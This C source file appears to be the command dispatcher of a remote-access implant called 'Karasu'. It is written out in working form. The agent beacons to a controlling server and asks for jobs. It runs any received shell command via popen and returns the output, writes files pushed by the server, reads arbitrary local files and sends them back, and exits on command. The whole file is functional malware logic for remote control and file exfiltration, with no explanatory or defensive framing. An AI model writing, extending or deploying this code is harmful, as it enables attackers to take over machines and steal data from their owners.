#include <Karasu.h>
#include <Command.h>
#include <Package.h>
#include <Core.h>

#define NUM_COMMANDS 4

static KARASU_COMMAND Commands[NUM_COMMANDS] = {
    { COMMAND_SHELL,    CommandShell    },
    { COMMAND_UPLOAD,   CommandUpload   },
    { COMMAND_DOWNLOAD, CommandDownload },
    { COMMAND_EXIT,     CommandExit     },
};

void CommandDispatcher(void) {
    PPACKAGE pkg     = NULL;
    PARSER   parser  = {0};
    PVOID    data    = NULL;
    SIZE_T   data_sz = 0;
    INT32    cmd     = 0;

    printf("[*] CommandDispatcher started\n");

    do {
        if (!Instance.Session.Connected)
            return;

        sleep((unsigned int)Instance.Config.Sleeping);

        pkg = PackageCreate(COMMAND_GET_JOB);
        PackageAddInt32(pkg, Instance.Session.AgentID);
        PackageTransmit(pkg, &data, &data_sz);

        if (data && data_sz > 0) {
            ParserNew(&parser, data, (UINT32)data_sz);

            do {
                cmd = ParserGetInt32(&parser);

                if (cmd != COMMAND_NO_JOB) {
                    printf("[*] Task => CommandID: [%d | 0x%x]\n", cmd, (unsigned)cmd);
                    int found = 0;
                    for (int i = 0; i < NUM_COMMANDS; i++) {
                        if (Commands[i].ID == (UINT32)cmd) {
                            Commands[i].Function(&parser);
                            found = 1;
                            break;
                        }
                    }
                    if (!found)
                        printf("[-] Command not found: 0x%x\n", (unsigned)cmd);
                } else {
                    printf("[*] No job\n");
                }

            } while (parser.Length > 4);

            free(data);
            data    = NULL;
            data_sz = 0;
            ParserDestroy(&parser);
        } else {
            printf("[-] Transport: no response\n");
            break;
        }

    } while (1);

    Instance.Session.Connected = FALSE;
}

void CommandShell(PPARSER parser) {
    printf("[*] Command::Shell\n");

    UINT32 cmd_len = 0;
    char*  cmd_str = ParserGetBytes(parser, &cmd_len);
    if (!cmd_str) return;

    PPACKAGE pkg    = PackageCreate(COMMAND_OUTPUT);
    FILE*    pipe   = popen(cmd_str, "r");
    BYTE*    output = NULL;
    SIZE_T   out_sz = 0;
    char     buf[1024];

    if (!pipe) {
        const char* err = "popen failed\n";
        PackageAddBytes(pkg, (BYTE*)err, strlen(err));
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    while (fgets(buf, sizeof(buf), pipe)) {
        SIZE_T blen = strlen(buf);
        output  = realloc(output, out_sz + blen);
        memcpy(output + out_sz, buf, blen);
        out_sz += blen;
    }
    pclose(pipe);

    if (output && out_sz > 0) {
        PackageAddBytes(pkg, output, out_sz);
        memset(output, 0, out_sz);
        free(output);
    } else {
        PackageAddBytes(pkg, (BYTE*)"", 0);
    }

    PackageTransmit(pkg, NULL, NULL);
}

void CommandUpload(PPARSER parser) {
    printf("[*] Command::Upload\n");

    UINT32 name_len = 0, data_len = 0;
    char*  filename = ParserGetBytes(parser, &name_len);
    BYTE*  content  = (BYTE*)ParserGetBytes(parser, &data_len);

    if (!filename || !content) return;

    filename[name_len] = '\0';

    PPACKAGE pkg = PackageCreate(COMMAND_UPLOAD);

    FILE* f = fopen(filename, "wb");
    if (!f) {
        printf("[-] fopen failed: %s\n", filename);
        PackageDestroy(pkg);
        return;
    }
    fwrite(content, 1, data_len, f);
    fclose(f);

    PackageAddInt32(pkg, data_len);
    PackageAddBytes(pkg, (BYTE*)filename, name_len);
    PackageTransmit(pkg, NULL, NULL);
}

void CommandDownload(PPARSER parser) {
    printf("[*] Command::Download\n");

    UINT32 name_len = 0;
    char*  filename = ParserGetBytes(parser, &name_len);
    if (!filename) return;

    filename[name_len] = '\0';

    PPACKAGE pkg = PackageCreate(COMMAND_DOWNLOAD);

    FILE* f = fopen(filename, "rb");
    if (!f) {
        printf("[-] fopen failed: %s\n", filename);
        PackageDestroy(pkg);
        return;
    }

    fseek(f, 0, SEEK_END);
    long file_sz = ftell(f);
    fseek(f, 0, SEEK_SET);

    BYTE* buf = malloc((size_t)file_sz);
    fread(buf, 1, (size_t)file_sz, f);
    fclose(f);

    PackageAddBytes(pkg, (BYTE*)filename, name_len);
    PackageAddBytes(pkg, buf, (SIZE_T)file_sz);

    memset(buf, 0, (size_t)file_sz);
    free(buf);

    PackageTransmit(pkg, NULL, NULL);
}

void CommandExit(PPARSER parser) {
    printf("[*] Command::Exit\n");
    (void)parser;
    exit(0);
}
